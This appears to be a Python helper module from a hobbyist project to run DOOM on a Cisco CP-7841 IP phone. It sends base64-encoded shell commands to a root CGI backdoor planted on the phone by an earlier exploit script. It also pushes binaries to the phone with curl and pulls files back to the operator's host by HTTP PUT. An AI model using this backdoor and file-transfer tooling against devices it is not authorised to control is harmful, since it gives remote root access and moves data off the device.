"""
phone.py — shared helpers for the CP-7841 DOOM pipeline scripts.

Everything goes through the root CGI backdoor installed by 00exploit.py:
    GET http://$PHONE_IP:$PHONE_CGI_PORT/cgi-bin/x.cgi?<base64 shell command>
which runs the command as root on the phone and returns stdout.

Files are pushed by serving them from the host (HTTP) and having the phone
curl them down to X.new + mv (never overwrite a running binary in place).
"""

import base64
import functools
import hashlib
import http.server
import os
import shutil
import socket
import subprocess
import threading
import time
import urllib.request

# No lab addresses baked in — set via env vars (or --target/--lhost flags on
# the step scripts). PHONE_IP and PHONE_LHOST are required where used.
TARGET = os.environ.get("PHONE_IP")            # the phone
LHOST = os.environ.get("PHONE_LHOST")          # your host, reachable from the phone
CGI_PORT = int(os.environ.get("PHONE_CGI_PORT", "8080"))    # root CGI backdoor port
HTTP_PORT = int(os.environ.get("PHONE_HTTP_PORT", "8878"))  # host staging server


def pcmd(cmd, timeout=25, target=None):
    """Run a shell command as root on the phone; return stdout (str)."""
    tgt = target or TARGET
    if not tgt:
        raise SystemExit("[!] no phone IP: export PHONE_IP or pass --target")
    url = "http://%s:%d/cgi-bin/x.cgi?%s" % (
        tgt, CGI_PORT, base64.b64encode(cmd.encode()).decode(),
    )
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except Exception as e:  # backdoor dead/absent
        return "\x00ERROR:%s" % e


def alive():
    out = pcmd("echo PONG", timeout=10)
    return out.strip() == "PONG"


def md5sum(path):
    h = hashlib.md5()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()



_SERVED = {}  # (bind, directory) -> port; one server per dir per process


def start_http_server(directory, port=None, bind=None):
    """Serve `directory` on host:port in a daemon thread; return base URL.
    One server per (bind, directory); if the port is taken (e.g. by our own
    server for another directory) the next free port is used."""
    bind = bind or LHOST
    port = port or HTTP_PORT
    if not bind:
        raise SystemExit("[!] no host IP: export PHONE_LHOST (address the phone can reach)")
    directory = os.path.abspath(directory)
    key = (bind, directory)
    if key not in _SERVED:
        handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=directory)
        try:
            httpd = http.server.ThreadingHTTPServer((bind, port), handler)
        except OSError:
            for p in range(port + 1, port + 11):
                try:
                    httpd = http.server.ThreadingHTTPServer((bind, p), handler)
                    port = p
                    break
                except OSError:
                    continue
            else:
                raise SystemExit("[!] cannot bind %s:%d — port held by another process? "
                                 "free it or set PHONE_HTTP_PORT" % (bind, port))
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        _SERVED[key] = port
    return "http://%s:%d" % (bind, _SERVED[key])


def push(local_path, remote_path, serve_dir, target=None, quiet=False):
    """Push a local file to the phone via HTTP + curl, md5-verified.

    Downloads to <remote>.new then mv -f into place: overwriting a *running*
    binary in place fails silently (ETXTBSY) on this device.
    """
    tgt = target or TARGET
    name = os.path.basename(remote_path)
    if serve_dir is None:
        serve_dir = os.path.dirname(local_path)
    base = start_http_server(os.path.abspath(serve_dir))
    want = md5sum(local_path)
    out = pcmd(
        "curl -s -m 60 -o {r}.new {b}/{n} && mv -f {r}.new {r} && chmod +x {r} && md5sum {r}".format(
            r=remote_path, b=base, n=name
        ),
        timeout=90,
        target=tgt,
    )
    got = out.split()[0] if out and out.split() else ""
    ok = got == want
    if not quiet:
        print("  %-14s %s (%s)" % (name, "OK" if ok else "FAILED", got[:8] or "no md5"))
    return ok


def pull_b64(remote_path, target=None):
    """Pull a file off the phone as base64 through the CGI (single ~100 KB blob)."""
    out = pcmd("base64 %s" % remote_path, target=target, timeout=60)
    lines = [ln.strip() for ln in out.splitlines() if ln.strip()]
    blob = "".join(ln for ln in lines if all(c in "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=" for c in ln))
    try:
        return base64.b64decode(blob)
    except Exception:
        return b""


PUT_PORT = int(os.environ.get("PHONE_PUT_PORT", "8882"))


def pull_put(remote_path, name=None, target=None, timeout=30):
    """Pull a file off the phone via gzip + HTTP PUT to a one-shot receiver.

    The CGI readback truncates around ~100 KB; this is the big-file channel
    (the 8845 screenshot tool dumps 1.5 MB). Requires the phone to reach
    LHOST:PUT_PORT. Returns the decompressed bytes (b"" on failure).
    """
    if not LHOST:
        raise SystemExit("[!] no host IP: export PHONE_LHOST")
    name = name or os.path.basename(remote_path)
    box = {}
    done = threading.Event()

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_PUT(self):
            n = int(self.headers.get("Content-Length", 0))
            box["data"] = self.rfile.read(n)
            self.send_response(200)
            self.end_headers()
            done.set()

        def log_message(self, *a):
            pass

    try:
        srv = http.server.ThreadingHTTPServer((LHOST, PUT_PORT), Handler)
    except OSError as e:
        raise SystemExit("[!] cannot bind %s:%d (%s) — free it or set PHONE_PUT_PORT"
                         % (LHOST, PUT_PORT, e))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        out = pcmd(
            "gzip -c %s > /tmp/_pp.gz && curl -s -m %d -T /tmp/_pp.gz "
            "http://%s:%d/%s; rc=$?; rm -f /tmp/_pp.gz; echo RC=$rc"
            % (remote_path, timeout, LHOST, PUT_PORT, name),
            target=target, timeout=timeout + 15)
        if not done.wait(timeout):
            return b""
        import gzip
        return gzip.decompress(box.get("data", b""))
    finally:
        srv.shutdown()


def push_big(local_path, remote_path, serve_dir, target=None, quiet=False):
    """Push a >1 MB file: gzip on host, split into 600 KB parts (the phone's
    curl fails on transfers over ~1 MB), reassemble + gunzip on the phone,
    md5-verified. Parts are written into serve_dir (served like push does)
    and removed afterwards."""
    import gzip
    tgt = target or TARGET
    want = md5sum(local_path)
    serve_dir = os.path.abspath(serve_dir or os.path.dirname(local_path))
    base = start_http_server(serve_dir)
    stem = "_big_%s" % os.path.basename(remote_path)
    gz = os.path.join(serve_dir, stem + ".gz")
    parts = []
    try:
        with open(local_path, "rb") as fin, gzip.open(gz, "wb") as fout:
            shutil.copyfileobj(fin, fout)
        with open(gz, "rb") as f:
            i = 0
            while True:
                chunk = f.read(600000)
                if not chunk:
                    break
                name = "%s.part%02d" % (stem, i)
                with open(os.path.join(serve_dir, name), "wb") as pf:
                    pf.write(chunk)
                parts.append(name)
                i += 1
        for name in parts:
            out = pcmd("curl -s -m 60 -o /tmp/%s %s/%s && md5sum /tmp/%s"
                       % (name, base, name, name), target=tgt, timeout=90)
            got = out.split()[0] if out.split() else ""
            if got != md5sum(os.path.join(serve_dir, name)):
                if not quiet:
                    print("  part %s FAILED" % name)
                return False
        out = pcmd(
            "cat /tmp/{s}.part* > /tmp/_big.gz && gunzip -c /tmp/_big.gz > {r}.new "
            "&& mv -f {r}.new {r} && rm -f /tmp/{s}.part* /tmp/_big.gz && md5sum {r}"
            .format(s=stem, r=remote_path), target=tgt, timeout=60)
    finally:
        for name in parts + [stem + ".gz"]:
            try:
                os.unlink(os.path.join(serve_dir, name))
            except OSError:
                pass
    got = out.split()[0] if out.split() else ""
    ok = got == want
    if not quiet:
        print("  %-14s %s (%s)" % (os.path.basename(remote_path),
                                   "OK" if ok else "FAILED", got[:8] or "no md5"))
    return ok


def ensure(cond, msg):
    if not cond:
        print("[!] " + msg)
        raise SystemExit(1)


def banner(s):
    print("\n=== %s ===" % s)
